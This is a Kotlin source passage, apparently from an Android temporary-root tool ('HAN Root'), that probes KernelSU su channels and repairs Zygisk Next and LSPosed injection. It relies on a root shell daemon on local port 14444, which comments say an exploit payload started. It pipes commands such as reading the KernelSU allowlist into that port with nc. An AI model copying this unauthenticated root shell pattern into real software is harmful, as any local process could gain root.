                    hanSuUnavailableUntil = System.currentTimeMillis() + 5_000
                    logSink?.invoke("HAN_SU_CHANNEL_FAIL: ${it.javaClass.simpleName}: ${it.message}")
                }
                null
            } ?: continue
            if (first == null) first = r
            if (isSuAuthRejection(r)) sawAuthRejection = true
            if (fallback == null && !execDenied(r)) fallback = r
            if (accept(r)) {
                preferredSuChannel = channel
                // 只要任一 su 通道可用，就异步尝试恢复 14444，让后续命令回到内置 han_su
                if (channel != 0 && System.currentTimeMillis() >= hanSuReviveUntil) {
                    thread(isDaemon = true) { runCatching { reviveHanSu() } }
                }
                return r
            }
        }
        // 仅当 su 明确返回「拒绝授权」特征时才提示前往管理器；
        // 设备尚未 Root（su 不存在 / 14444 未起 / Shizuku 不可用）不能误报为「拒绝授权」。
        if (fallback == null && sawAuthRejection) {
            notifySuAuthRequired("execSu 三级 su 通道均被管理器拒绝")
        }
        return fallback ?: first ?: throw IllegalStateException("无可用 Root 通道")
    }

    /**
     * 【2026-12-29 issue #5 后续】只探测 KernelSU / su_compat 的真实 su 是否就绪。
     * 与 execSu() 不同：这里只走 App 本地 /system/bin/su 与 Shizuku shell 的 su -c，
     * 绝不复用 14444 han_su（旧 root_payload 的 uid=0 不能代表 KernelSU su 已就绪）。
     * 成功时返回 stdout 为 "0" 的 ExecResult，否则返回 null。
     */
    private fun probeKsuSu(timeoutMs: Int = 8_000): ExecResult? {
        val local = runCatching { execLocalRoot("id -u", timeoutMs) }.getOrNull()
        if (local != null && local.exitCode == 0 && local.stdout.trim() == "0") return local
        val viaShizuku = runCatching { exec("su -c 'id -u'", timeoutMs) }.getOrNull()
        if (viaShizuku != null && viaShizuku.exitCode == 0 && viaShizuku.stdout.trim() == "0") return viaShizuku
        return null
    }

    /**
     * 判断 KernelSU 是否真正就绪：
     * 1) 优先本地 /system/bin/su 与 Shizuku su -c（probeKsuSu）；
     * 2) App(uid 10332) 在 Enforcing 下可能被 SELinux 拦住 /system/bin/su，Shizuku 也可能未启动，
     *    此时以 14444 守护自身 SELinux 域兜底：`han_su id` 返回 context=u:r:ksu:s0 说明守护
     *    已经被 KernelSU su 重建过、su_compat 确实生效；若为 u:r:ueventd:s0，则是 [3/7]
     *    pwn_stage 直接拉的独立 root，不代表 KSU 越狱，绝不能判成功。
     */
    fun isKsuRootReady(): Boolean {
        if (probeKsuSu() != null) return true
        val out = runCatching { execIndependentSu("id", 4_000) }.getOrNull()
            ?.let { (it.stdout + it.stderr).trim() }.orEmpty()
        return out.contains("uid=0(root)") && out.contains("context=u:r:ksu:s0")
    }

    /** 只走本地 KernelSU su，绝不回退 Shizuku。用于 zygote/system_server 重启窗口内的命令：
     *  这类命令会打断 framework，回退到 Shizuku 远程进程会在 waitFor() 上永久卡死。 */
    private fun execLocalSuOnly(cmd: String, timeoutMs: Int = 8_000): ExecResult =
        execLocalRoot(cmd, timeoutMs)

    /** 最近一次 lspctl status 探测输出，供日志页排查「未加载」原因 */
    @Volatile var lastLspStatus: String = ""

    data class FeatureVersions(val zygisk: String = "", val lsposed: String = "")

    /** 读取 Zygisk Next / LSPosed 已安装模块版本（兼容 modules_update 暂存区）。
     *  功能页高频轮询调用，execSu(log=false) 不写命令日志避免刷屏。 */
    fun featureVersions(): FeatureVersions = runCatching {
        val cmd = """
            for id in zygisksu zygisk_lsposed; do
              for base in /data/adb/modules /data/adb/modules_update; do
                p="${'$'}base/${'$'}id/module.prop"
                if [ -f "${'$'}p" ]; then
                  v=${'$'}(grep -m1 '^version=' "${'$'}p" | cut -d= -f2- | tr -d '\r')
                  echo "${'$'}id=${'$'}v"
                  break
                fi
              done
            done
        """.trimIndent()
        val r = execSu(cmd, timeoutMs = 8_000, log = false)
        val out = r.stdout + r.stderr
        // 只保留 v + 数字版本段，如 1.5.3-880-22a1bf5-release → v1.5.3、1.9.2 (7345) → v1.9.2
        fun parse(id: String): String {
            val raw = Regex("""(?m)^$id=(.+)$""").find(out)?.groupValues?.get(1)?.trim().orEmpty()
            if (raw.isEmpty()) return ""
            val num = Regex("""^v?(\d+(?:\.\d+)+)""").find(raw)?.groupValues?.get(1)
            return num?.let { "v$it" } ?: raw
        }
        FeatureVersions(parse("zygisksu"), parse("zygisk_lsposed"))
    }.getOrDefault(FeatureVersions())

    /** 检测 LSPosed 是否已成功运行（lspd 在线且 system_server 已注入）。
     *  必须以 lspctl 的 `System server: connected` 为准：socket 的 ueventd context 跑不了
     *  lspctl（报 "Android runtime environment is unavailable; use su instead of tsu"），
     *  因此不能只认第一条 su 通道的结果，要遍历到真正能跑 lspctl 的通道为止。 */
    fun lsposedActive(): Boolean = runCatching {
        val cmd = """
            LSPCTL=""
            for p in /data/adb/ksu/bin/lspctl /data/adb/modules/zygisk_lsposed/bin/lspctl; do
              [ -x "${'$'}p" ] && LSPCTL="${'$'}p" && break
            done
            [ -z "${'$'}LSPCTL" ] && LSPCTL="lspctl"
            "${'$'}LSPCTL" status 2>&1
        """.trimIndent()
        val r = execSu(cmd, timeoutMs = 8_000, accept = { out ->
            val s = out.stdout
            s.contains("System server: connected", ignoreCase = true) ||
                s.contains("LSPosed", ignoreCase = true) ||
                s.contains("cannot connect", ignoreCase = true)
        })
        val text = (r.stdout + r.stderr).trim()
        lastLspStatus = text.take(300)
        text.contains("System server: connected", ignoreCase = true)
    }.getOrDefault(false)

    enum class SuState { OK, NO_ROOT, DENIED, UNKNOWN }

    /** 不依赖 root 判断临时 KernelSU 模块是否仍加载（关闭 Shell 授权后 su 会隐藏，但模块还在） */
    fun isKernelRootLoaded(): Boolean = runCatching {
        val modules = File("/proc/modules").let { if (it.canRead()) it.readText() else "" }
        modules.contains("kernelsu", ignoreCase = true) ||
            File("/sys/module/kernelsu").exists()
    }.getOrDefault(false)

    /** 内置 14444 root 守护是否仍在线（软重启会杀掉它，但内核 ko 还在） */
    fun isHanSuAlive(): Boolean = runCatching {
        val r = execIndependentSu("id", 2_000, log = false)
        r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
    }.getOrDefault(false)

    /**
     * 区分 Shizuku 的 su 失败原因：
     * - NO_ROOT：su 不可用，且内核里确实没有临时 Root 模块；
     * - DENIED：su 不可用，但 KernelSU 模块仍在（Shell 授权被关闭时 su 会报 inaccessible/not found）；
     * - UNKNOWN：其他错误。
     */
    fun shellSuState(): SuState {
        // Root 后优先检测 HAN Root 自己的本地 KernelSU su，不再要求 Shizuku。
        val local = runCatching { execLocalRoot("id", 8_000) }.getOrNull()
        val localOut = local?.let { (it.stdout + it.stderr).trim() }.orEmpty()
        if (local != null && local.exitCode == 0 && localOut.contains("uid=0(root)")) {
            return SuState.OK
        }
        val r = runCatching { exec("su -c id", timeoutMs = 8_000) }.getOrNull() ?: return SuState.UNKNOWN
        val out = (r.stdout + r.stderr).trim()
        if (r.exitCode == 0 && out.contains("uid=0(root)")) return SuState.OK
        val lower = (localOut + "\n" + out).lowercase()
        return when {
            lower.contains("inaccessible") || lower.contains("not found") ||
                lower.contains("no such file") ->
                if (isKernelRootLoaded()) SuState.DENIED else SuState.NO_ROOT
            lower.contains("denied") || lower.contains("not allowed") ||
                lower.contains("rejected") || lower.contains("permission") -> SuState.DENIED
            else -> if (isKernelRootLoaded()) SuState.DENIED else SuState.UNKNOWN
        }
    }

    /**
     * 直接读 KernelSU allowlist 判断 Shell（uid 2000 / com.android.shell）是否已获 root 授权。
     * 【2026-12-24 实测】magic mount 的 su 是内核 execve 时按进程动态投影的，对 App/Shizuku
     * 常驻进程不稳：同一台机 16:49 本地 su 通、17:00 入口 su -c id 却失败，导致明明已给
     * Shell 授权仍弹「请给 Shell 授权」。授权名单才是权威依据，不受投影时机抖动影响。
     * allowlist 结构（头部 12 字节 "USK" + 版本 + 标志 + 条目数；每条 0x310 字节）：
     *   0x000 包名(128B)、0x100 uid(u32 LE)、0x104 allow_su(u8, 1=已授权)、0x2bc context。
     * 走 printf | nc 127.0.0.1 14444（经 Shizuku exec，与 [3/7]~[7/7] 同一条已验证通道）读取，
     * 不用 execRootSocket 直连：14444 是持久 shell 不主动关闭输出流，Java Socket 的
     * readText() 会阻塞超时。log=false 避免 base64 刷进运行日志；全程不依赖 su。
     */
    /** 14444 暂不可用时短暂跳过 allowlist 读取，避免每次点按钮都白等一整个超时窗口 */
    @Volatile
    private var allowlistReadFailUntil = 0L

    private fun isPkgRootAuthorized(pkgName: String): Boolean = runCatching {
        if (System.currentTimeMillis() < allowlistReadFailUntil) return@runCatching false
        // 【坑 2026-12-26】14444 是持久 root shell，不会主动关闭 stdout：
        // 裸 `printf ... | nc 127.0.0.1 14444` 会一直等服务端 EOF，直到 8s 超时
        // （18:14:16 exit=-1），导致点「修复 LSP」后二十多秒才出现「正在修复」。
        // `-q 1` 让 nc 在 stdin EOF 1 秒后退出，配合 2s socket 超时与 3s 总超时。
        val script = "printf '%s\\n' 'base64 -w0 /data/adb/ksu/.allowlist' | nc -q 1 -w 2 127.0.0.1 14444"
        val b64 = exec(script, 3_000, log = false).stdout.trim()
        if (b64.isEmpty()) {
            allowlistReadFailUntil = System.currentTimeMillis() + 3_000
            return@runCatching false
        }
        val data = Base64.decode(b64, Base64.DEFAULT)
        if (data.size < 12 || data[0] != 'U'.code.toByte() ||
            data[1] != 'S'.code.toByte() || data[2] != 'K'.code.toByte()) {
            return@runCatching false
        }
        val recSize = 0x310
        // 文件尾可能不足整条记录（实测 4 条但末尾少 4 字节），上限必须向上取整，
        // 否则整除会把最后一条 com.android.shell 截掉；循环内有越界保护。
        val maxRecords = (data.size - 12 + recSize - 1) / recSize
        val count = minOf(
            ByteBuffer.wrap(data, 8, 4).order(ByteOrder.LITTLE_ENDIAN).int,
            maxRecords
        )
        for (i in 0 until count) {
            val off = 12 + i * recSize
            if (off + 0x108 > data.size) break
            var end = off
            while (end < off + 128 && data[end].toInt() != 0) end++
            val pkg = String(data, off, end - off, Charsets.UTF_8)
            val allowSu = data[off + 0x104].toInt() and 0xff
            if (pkg == pkgName && allowSu != 0) return@runCatching true
        }
        false
    }.getOrDefault(false)

    fun isShellRootAuthorized(): Boolean = isPkgRootAuthorized("com.android.shell")

    fun isSelfRootAuthorized(): Boolean = isPkgRootAuthorized("com.sunday.hanroot")

    /**
     * 判断当前是否存在可用的 Root 通道：内置 han_su（14444 ksu 域）优先，
     * 再回退 allowlist / Shizuku su / 本地 su。
     * 【2026-12-27 实测】allowlist 四项 allow 全为 0、Shizuku 停用时，
     * 旧实现只看 allowlist + KSU su，导致 LSPosed 已 `System server: connected`
     * 却仍判定 rootReady=false、界面一直显示「修复 LSPosed」。UI 状态判定必须
     * 走与修复链路一致的内置 han_su 优先逻辑。
     */
    fun isRootedViaSu(): Boolean {
        val hanOk = runCatching {
            val r = execIndependentSu("id", 4_000, log = false)
            r.exitCode == 0 && (r.stdout + r.stderr).contains("uid=0(root)")
        }.getOrDefault(false)
        if (hanOk) return true
        return isSelfRootAuthorized() || shellSuState() == SuState.OK || isShellRootAuthorized()
    }

    private val LSP_PRESTART_SCRIPT: String = """#!/system/bin/sh
DAEMON=/data/adb/modules/zygisk_lsposed/daemon
TRACE=/data/local/tmp/lsp_prestart_trace.log
OLD_ZP=${'$'}(pidof zygote64)
echo "T0 ${'$'}(date '+%H:%M:%S') watcher begin old_zygote=${'$'}OLD_ZP" > "${'$'}TRACE"
# 先清掉旧 lspd 及其 wrapper，避免多 daemon 抢 monitor
for p in ${'$'}(ps -A -o PID,ARGS | awk '/zygisk_lsposed\/daemon --force/ && !/awk/ {print ${'$'}1}'); do kill -9 ${'$'}p 2>/dev/null; done
for p in ${'$'}(pidof lspd); do kill -9 ${'$'}p 2>/dev/null; done
# 等 soft-reboot 真正开始（boot_completed 清 0），再等新 zygote64 出现
i=0
while [ ${'$'}i -lt 80 ]; do
  [ "${'$'}(getprop sys.boot_completed)" = "0" ] && break
  sleep 0.1
  i=${'$'}((i+1))
done
echo "BC0 ${'$'}(date '+%H:%M:%S') boot_completed=0" >> "${'$'}TRACE"
j=0
while [ ${'$'}j -lt 300 ]; do
  NZ=${'$'}(pidof zygote64)
  if [ -n "${'$'}NZ" ] && [ "${'$'}NZ" != "${'$'}OLD_ZP" ]; then break; fi
  sleep 0.1
  j=${'$'}((j+1))
done
echo "NEW_ZYGOTE ${'$'}(date '+%H:%M:%S.%N') pid=${'$'}(pidof zygote64) old=${'$'}OLD_ZP" >> "${'$'}TRACE"
# 此刻 emulated-soft-reboot.sh 早已执行完、post-fs-data/start 已进行；
# system_server 注入桩还有约 12s 连接重试窗口，此时拉 daemon（约 3s 建 bridge）刚好赶上。
setsid "${'$'}DAEMON" --force </dev/null >/data/local/tmp/han_lspd.log 2>&1 &
echo "DAEMON_LAUNCHED ${'$'}(date '+%H:%M:%S')" >> "${'$'}TRACE"
k=0
while [ ${'$'}k -lt 20 ]; do
  sleep 2
  echo "poll k=${'$'}k bc=${'$'}(getprop sys.boot_completed) mon=${'$'}(cat /data/adb/lspd/monitor 2>/dev/null)" >> "${'$'}TRACE"
  k=${'$'}((k+1))
done
"""

    /**
     * 修复临时 Root 下 LSPosed 未生效。
     *
     * 完整成功路径（2026-12-19 08:49 真机逐步坐实）：
     * - 关闭内置 Zygisk(NyaZygisk)，改由独立 ZygiskNext(zygisksu) 接管注入。
     * - 若注入链坏（znctl 报 Last injection failed / failed to connect / inject_state≠1），
     *   先 `ksud soft-reboot` 重建 → znctl 恢复 zygote_states:2 / inject_state:1。
     * - 手动拉起 LSPosed daemon（走 Shizuku su，不能用 14444 socket）：
     *   `setsid /data/adb/modules/zygisk_lsposed/daemon --force` → lspctl 可读但 not connected。
     * - `setprop ctl.restart zygote` 软重启 zygote → System server: connected，ko 不丢、Root 保留。
     *
     * 致命教训（2026-12-18~19 真机验证）：
     * - 【必须】先关内置 Zygisk。内置 NyaZygisk enabled 时，手动 lspd 与 zygote 重启
     *   都会触发完整内核 panic（sys.resettype=abnormal:AP_S_PANIC、ro.boot.init_fatal_panic=true），
     *   临时 ko 随之丢失。关掉内置、只用独立 zygisksu 后，soft-reboot 与 zygote 重启均不丢 Root。
     * - 绝不执行 `ksud zygisk on`（那会重新打开内置 Zygisk，回到 panic 路径）。
     * - daemon 与 zygote 重启命令必须走 Shizuku su 通道：execRoot 的 14444 socket 在后台
     *   setsid / framework 重启时会因输出流继承或连接断开而失败。
     * - daemon wrapper 会 segfault 但 lspd 能起；以 `lspctl status` 能读出版本为准，
     *   注入成功以 `System server: connected` 为准。
     *
     * 返回状态前缀：OK / NEED_SOFT_REBOOT（Zygisk 未注入，需先软重启） / NEED_REBOOT（注入未恢复）
     */
    /** ZygiskNext 是否已注入当前 zygote；未注入时不允许直接执行 LSPosed 修复。 */
    private fun isZygiskInjected(status: String): Boolean =
        status.contains("inject_state:1", ignoreCase = true) &&
                !status.contains("zygote_states:0", ignoreCase = true) &&
                !status.contains("Last injection failed", ignoreCase = true) &&
                !status.contains("User requested to exit", ignoreCase = true) &&
                !status.contains("failed to connect", ignoreCase = true) &&
                !status.contains("not running", ignoreCase = true)

    /** 兼容不同 LSPosed 模块打包布局：daemon 可能在根目录或 bin/，也可能还在 modules_update */
    private val FIND_LSP_DAEMON = """
        D=""
        for d in /data/adb/modules/zygisk_lsposed/daemon /data/adb/modules/zygisk_lsposed/bin/daemon /data/adb/modules_update/zygisk_lsposed/daemon /data/adb/modules_update/zygisk_lsposed/bin/daemon; do
          [ -x "${'$'}d" ] && D="${'$'}d" && break
        done
    """.trimIndent()

    fun fixLsposed(): Result<String> = runCatching {
        val KSUD = "/data/adb/ksu/bin/ksud"
        val LSPCTL = "/data/adb/ksu/bin/lspctl"

        // 0) 先实测 su 通道本身能拿到 uid=0，再区分「通道坏」与「文件缺失」。
        //    【2026-12-25 MAG-AN00 实测】su 未通时 execSu 返回 127 / inaccessible or not found，
        //    旧逻辑看不到 HAS_KSUD 就误报「未找到 ksud」。错误文案带「Root 通道 / 授权」，
        //    让 MainActivity 弹「给 HAN Root 授权」引导，而不是笼统的「修复失败」Toast。
        var probe = runCatching { execSu("id", timeoutMs = 8_000) }.getOrNull()
        var probeText = probe?.let { it.stdout + it.stderr }.orEmpty()
        if (probe == null || !probeText.contains("uid=0")) {
            // 内置 su 优先：首次探测失败时先借 su -c 把 14444 守护重建为 ksu 域再复验，
            // 避免 ueventd 域守护卡死时直接降级到 Shizuku 或误报授权。
            runCatching { ensureKsuContextDaemon() }
            probe = runCatching { execSu("id", timeoutMs = 8_000) }.getOrNull()
            probeText = probe?.let { it.stdout + it.stderr }.orEmpty()
        }
        if (probe == null || !probeText.contains("uid=0")) {
            // 【2026-12-26】软重启后 shizuku_server 可能进程仍在但 binder 已失效，
            // 此时 execSu 只剩 14444（可能已断）+ App 本地 su（allowlist 未命中），
            // 旧文案误导用户去给 Root 授权，实际只需重启 Shizuku 服务。
            if (!shizukuAvailable()) {
                // 最后再试一次把 14444 守护换成 ksu 域；若失败说明当前没有任何可用 su 通道
                // （既无 Shizuku，也无已授权的本地 su），此时不能凭空拉起内置 su。
                runCatching { ensureKsuContextDaemon() }
                throw IllegalStateException(
                    "SHIZUKU_DOWN:内置 su 守护未就绪且 Shizuku 服务不可用，请先跑一次一键 Root 或重启 Shizuku 服务后重试"
                )
            }
            throw IllegalStateException("Root 通道不可用（su 未返回 uid=0），请在管理器给 HAN Root 授权后重试")
        }

        // 0) 再清看门狗计数，避免后续软重启被 rescue-party 抬成完整重启；删不掉就中止修复。
        clearWatchdog().getOrThrow()
        logSink?.invoke("WATCHDOG_CLEARED_BEFORE_LSP_FIX")

        // 0) 基础校验：ksud 与 LSPosed daemon 必须在（全部走 su，socket 的 ueventd context 跑不了这些）
        //    exit 126/127 或被 execDenied 判定为通道拒绝时按 Root 通道报错，只有命令真执行了才判文件缺失。
        val kchk = execSu("[ -x $KSUD ] && echo HAS_KSUD || echo NO_KSUD", timeoutMs = 8_000)
        if (kchk.exitCode == 126 || kchk.exitCode == 127 || execDenied(kchk)) {
            throw IllegalStateException("Root 通道执行失败（exit=${kchk.exitCode}），请确认已在管理器给 HAN Root 授权")
        }
        if (!(kchk.stdout + kchk.stderr).contains("HAS_KSUD")) {
            throw IllegalStateException("未找到 ksud（$KSUD 不存在或不可执行）")
        }
        // 0) 模块完整性检查：Zygisk Next(zygisksu) 与 LSPosed(zygisk_lsposed) 都必须已安装且未禁用。
        //    【2026-12-25 误报修复】ksud 安装脚本里 `$BOOTMODE && MODDIRNAME=modules_update`：
        //    在运行中的系统里装模块时，文件先落在 /data/adb/modules_update/<id>，要等软重启/
        //    开机才合并到 /data/adb/modules/<id>。旧检查只看后者，刚装完会误报「缺少模块」。
        //    现在两处都认；若仅在 modules_update 中，返回 MODULES_PENDING 引导先软重启激活。
        val mchk = execSu(
            """Z=0; L=0; P=0
                |# 新装/更新时 KSU 会在 modules/<id> 下只留 module.prop + update 标记，
                |# 真正文件在 modules_update/<id>；这种占位目录不能当作已生效模块。
                |if [ -f /data/adb/modules_update/zygisksu/module.prop ] && [ ! -e /data/adb/modules_update/zygisksu/disable ] && [ ! -e /data/adb/modules_update/zygisksu/remove ]; then Z=1; P=1
                |elif [ -f /data/adb/modules/zygisksu/module.prop ] && [ ! -e /data/adb/modules/zygisksu/disable ] && [ ! -e /data/adb/modules/zygisksu/remove ]; then
                |  Z=1
                |  if [ -e /data/adb/modules/zygisksu/update ] || [ ! -x /data/adb/modules/zygisksu/bin/zygiskd ]; then P=1; fi
                |fi
                |if [ -f /data/adb/modules_update/zygisk_lsposed/module.prop ] && [ ! -e /data/adb/modules_update/zygisk_lsposed/disable ] && [ ! -e /data/adb/modules_update/zygisk_lsposed/remove ]; then L=1; P=1
                |elif [ -f /data/adb/modules/zygisk_lsposed/module.prop ] && [ ! -e /data/adb/modules/zygisk_lsposed/disable ] && [ ! -e /data/adb/modules/zygisk_lsposed/remove ]; then
                |  L=1
                |  if [ -e /data/adb/modules/zygisk_lsposed/update ] || [ ! -x /data/adb/modules/zygisk_lsposed/lspctl ] || [ ! -x /data/adb/modules/zygisk_lsposed/daemon ]; then P=1; fi
                |fi
                |echo Z=${'$'}Z L=${'$'}L P=${'$'}P""".trimMargin(),
            timeoutMs = 8_000
        )
        if (mchk.exitCode == 126 || mchk.exitCode == 127 || execDenied(mchk)) {
            throw IllegalStateException("Root 通道执行失败（exit=${mchk.exitCode}），请确认已在管理器给 HAN Root 授权")
        }
        val mm = Regex("""Z=(\d+) L=(\d+) P=(\d+)""").find(mchk.stdout + mchk.stderr)
        val hasZygisk = mm?.groupValues?.get(1) == "1"
        val hasLsposed = mm?.groupValues?.get(2) == "1"
        val modulesPending = mm?.groupValues?.get(3) == "1"
        if (!hasZygisk || !hasLsposed) {
            val missing = buildList {
                if (!hasZygisk) add("Zygisk Next（zygisksu）")
                if (!hasLsposed) add("LSPosed（zygisk_lsposed）")
            }
            throw IllegalStateException(
                "MISSING_MODULES:未安装或未启用：${missing.joinToString("、")}。" +
                    "请先在 KernelSU / SukiSU 管理器中安装并启用这些模块，再点「修复 LSPosed」。"
            )
        }
        if (modulesPending) {
            // 模块已安装但还在 modules_update 暂存区：此刻还无法注入/拉 daemon，
            // 明确提示软重启激活，而不是误报「缺少模块」。
            throw IllegalStateException("MODULES_PENDING:模块已安装，尚未生效，需要软重启激活")
        }
        val dchk = execSu(
            "$FIND_LSP_DAEMON\n[ -n \"${'$'}D\" ] && echo \"HAS_LSP:${'$'}D\" || echo NO_LSP",
            timeoutMs = 8_000
        )
        if (dchk.exitCode == 126 || dchk.exitCode == 127 || execDenied(dchk)) {
            throw IllegalStateException("Root 通道执行失败（exit=${dchk.exitCode}），请确认已在管理器给 HAN Root 授权")
        }
        val daemonPath = Regex("""HAS_LSP:(.+)""")
            .find(dchk.stdout + dchk.stderr)?.groupValues?.get(1)?.trim().orEmpty()
        if (daemonPath.isEmpty()) {
            throw IllegalStateException(
                "MISSING_MODULES:LSPosed 模块文件不完整（缺少 daemon），请在管理器重新安装 LSPosed 模块。"
            )
        }

        // 1) 若已注入直接返回成功（先确认 lspctl 真存在，避免文件缺失的 exit 127 被误报成 Root 通道失败）
        val before = execSu(
            "L=\"\"; " +
                "for p in /data/adb/ksu/bin/lspctl /data/adb/modules/zygisk_lsposed/lspctl " +
                "/data/adb/modules/zygisk_lsposed/bin/lspctl; do " +
                "[ -e \"${'$'}p\" ] && L=\"${'$'}p\" && break; done; " +
                "if [ -z \"${'$'}L\" ]; then echo NO_LSPCTL; " +
                "elif [ ! -x \"${'$'}L\" ]; then echo LSPCTL_NOT_EXEC; " +
                "else echo \"HAS_LSPCTL:${'$'}L\"; \"${'$'}L\" status 2>&1; fi",
            timeoutMs = 8_000
        )
        val beforeText = before.stdout + before.stderr
        if (beforeText.contains("NO_LSPCTL") || beforeText.contains("LSPCTL_NOT_EXEC")) {
            throw IllegalStateException(
                "MISSING_MODULES:LSPosed 模块文件不完整（lspctl 不存在或不可执行），请在管理器重新安装 LSPosed 模块。"
            )
        }
        if (beforeText.contains("System server: connected", ignoreCase = true)) {
            return@runCatching "OK"
        }
        if (before.exitCode == 126 || before.exitCode == 127) {
            throw IllegalStateException("Root 通道执行失败（lspctl exit=${before.exitCode}），未执行软重启，请检查 HAN Root 授权")
        }

        // 2) 已移除 `ksud zygisk status/off` 死检查：官方/35257 的 ksud 不支持 zygisk 子命令，
        //    每次必返回 unrecognized subcommand；本流程使用独立 Zygisk Next（zygisksu），
        //    其守护进程由软重启的模块 post-fs-data.sh 拉起。

        // 3) 【2026-12-25 PGT-AN10 卡死根因】绝不再调用 `ksud soft-reboot`：
        //    Zygisk Next 1.5.3 自带 emulated-soft-reboot.sh 只有一行 `zygiskd exit`，
        //    ksud soft-reboot 会先让它主动退出（日志里的 `err:❌ User requested to exit!`），
        //    再执行 Android `stop`/`waitsys`/`start` 停启整个 framework，但 ksud 明确
        //    `services already started, skipping` 跳过模块 post-fs-data/service.sh，
        //    导致 zygiskd 停了再也没人拉起；同时 ksud 阻塞在 `waiting for boot complete`，
        //    屏幕黑屏/卡住数分钟（12:03:54→12:08:21 实证）。
        //    改为定向恢复：ZN 官方脚本重拉 zygiskd → 拉唯一 lspd → 必要时只重启 zygote。
        //    全程通过 suLocal() 走 execSu()（内置 han_su 优先，Shizuku/本地 su 兜底，均有超时上界）。

        // 3.1) 只读确认 ZN 已注入；未注入时绝不在 live 系统跑 post-fs-data.sh（会硬重启），
        //      改由软重启重建注入链后再点修复。
        val znOk = ensureZygiskDaemon()
        logSink?.invoke("LSP_ZN_RESTORED=$znOk")
        if (!znOk) {
            // 完整重启对临时 Root 是死循环：每次开机后无 Root，需等 uptime>=180s 才
            // late-load kernelsu.ko，此时 zygote 早已运行，ZN 的 post-fs-data 注入窗口已过。
            // 交由 MainActivity 弹「需要先软重启」确认框，用户确认后执行 softReboot()，
            // 软重启保留临时 Root 并重建 ZN 注入链，回来再点「修复 LSPosed」即可。
            throw IllegalStateException(
                "NEED_SOFT_REBOOT:当前 Zygisk Next 未注入 zygote，需要先软重启激活模块"
            )
        }

        // 3.2) LSPosed daemon 不在线时拉起唯一一个新 daemon
        var lspText = suLocal("$LSPCTL status 2>&1")
        if (!lspText.contains("LSPosed", ignoreCase = true) ||
            lspText.contains("cannot connect", ignoreCase = true)
        ) {
            suLocal("setsid $daemonPath --force </dev/null >/data/local/tmp/han_lspd.log 2>&1 &")
            for (i in 0 until 12) {
                Thread.sleep(1000)
                lspText = suLocal("$LSPCTL status 2>&1")
                if (lspText.contains("LSPosed", ignoreCase = true) &&
                    !lspText.contains("cannot connect", ignoreCase = true)) break
            }
        }
        logSink?.invoke("LSP_DAEMON_STATE: ${lspText.take(160)}")

        // 3.3) system_server 还未连上 bridge 时，只重启 zygote（不执行 stop/start，不丢临时 Root）
        for (round in 0..1) {
            if (lspText.contains("System server: connected", ignoreCase = true)) {
                return@runCatching "OK"
            }
            if (round == 1) break
            logSink?.invoke("LSP_RESTART_ZYGOTE_ONLY")
            suLocal("setprop ctl.restart zygote", 6_000)
            for (i in 0 until 15) {
                Thread.sleep(2000)
                lspText = suLocal("$LSPCTL status 2>&1")
                if (lspText.contains("System server: connected", ignoreCase = true)) {
                    return@runCatching "OK"
                }
            }
        }
        val znText = suLocal("/data/adb/ksu/bin/znctl status 2>&1")
        throw IllegalStateException(
            "修复未完成（ZN: ${znText.take(80)}；LSP: ${lspText.take(80)}），请完整重启后重试"
        )
    }

    /**
     * 修复 LSP 全链路统一走 execSu()（内置 han_su → Shizuku su → 本地 su），
     * 不再只认 App 自身 UID 的本地 su：allowlist 异步填充期间本地 su 会返回空，
     * 导致 znctl/lspctl 查询失败、误判「ZN 未注入」而要用户完整重启。
     * exec() 已有确定超时上界，framework 重启窗口也不会永久卡死。
     */
    private fun suLocal(cmd: String, timeoutMs: Int = 8_000): String {
        val r = runCatching { execSu(cmd, timeoutMs) }.getOrNull() ?: return ""
        return (r.stdout + "\n" + r.stderr).trim()
    }

    /**
     * 只读检查 Zygisk Next 是否已注入 zygote；绝不在已启动的系统上执行 ZN 的
     * post-fs-data.sh / service.sh 去强制重拉 zygiskd。
     *
     * 【2026-12-26 硬重启根因】PGT-AN10 11:35:11 与 REA-AN00 22:21:16 两份日志
     * 都停在 `LSP_ZN_RESTART:` 之后立刻硬重启：late-load KernelSU 后 zygote 已运行，
     * 此时跑 ZN post-fs-data.sh 会拉起 zygiskd 对正在运行的 zygote 做 live ptrace
     * 注入，触发内核 panic（AP_S_PANIC）。ZN 注入只能由软重启/开机流程重建，
     * 不能在 live 系统里强推。这里改成只读判定，由调用方引导用户软重启。
     */
    /** 查询 ZygiskNext 当前是否已注入 zygote（功能页状态显示用） */
    fun zygiskInjected(): Boolean = runCatching {
        isZygiskInjected(suLocal("/data/adb/ksu/bin/znctl status 2>&1"))
    }.getOrDefault(false)

    private fun ensureZygiskDaemon(): Boolean {
        val znctl = "/data/adb/ksu/bin/znctl"
        val znText = suLocal("$znctl status 2>&1")
        if (isZygiskInjected(znText)) return true
        logSink?.invoke("LSP_ZN_NOT_INJECTED: ${znText.take(160)}")
        return false
    }

    /**
     * 软重启后补拉 LSPosed daemon（临时 Root 下 daemon 不会随 soft-reboot 自启）。
     * 仅在 ZygiskNext 已注入（inject_state:1）且 lspctl 连不上 daemon 时执行，
     * 全程静默、只写日志，不重启 zygote/system_server，零卡屏风险。
     * 由 MainActivity.checkRootState() 在 lsp_fix_pending 标记下调用一次。
     */
    fun ensureLspDaemon(): Result<String> = runCatching {
        val LSPCTL = "/data/adb/ksu/bin/lspctl"
        val ZNCTL = "/data/adb/ksu/bin/znctl"
        if (!isZygiskInjected(suLocal("$ZNCTL status 2>&1")) && !ensureZygiskDaemon()) {
            return@runCatching "SKIP_NO_ZYGISK"
        }
        val s = suLocal("$LSPCTL status 2>&1")
        if (s.contains("LSPosed", ignoreCase = true) &&
            !s.contains("cannot connect", ignoreCase = true)) {
            if (s.contains("System server: connected", ignoreCase = true)) {
                return@runCatching "STARTED_CONNECTED"
            }
            logSink?.invoke("LSP_DAEMON_ONLINE_BUT_SYS_NOT_CONNECTED")
            return@runCatching "STARTED_SYS_NOT_CONNECTED"
        }
        // ksud services 在软重启后会因 `services already started, skipping` 跳过模块脚本，
        // 这里直接拉唯一 daemon（脱离 App 生命周期），本地 su 通道执行。
        val dchk = suLocal("$FIND_LSP_DAEMON\n[ -n \"${'$'}D\" ] && echo \"HAS_LSP:${'$'}D\" || echo NO_LSP")
        val daemonPath = Regex("""HAS_LSP:(.+)""").find(dchk)?.groupValues?.get(1)?.trim().orEmpty()
        if (daemonPath.isEmpty()) return@runCatching "DAEMON_FILE_MISSING"
        suLocal("setsid $daemonPath --force " +
            "</dev/null >/data/local/tmp/han_lspd.log 2>&1 &")
        var daemonOnline = false
        for (i in 0 until 20) {
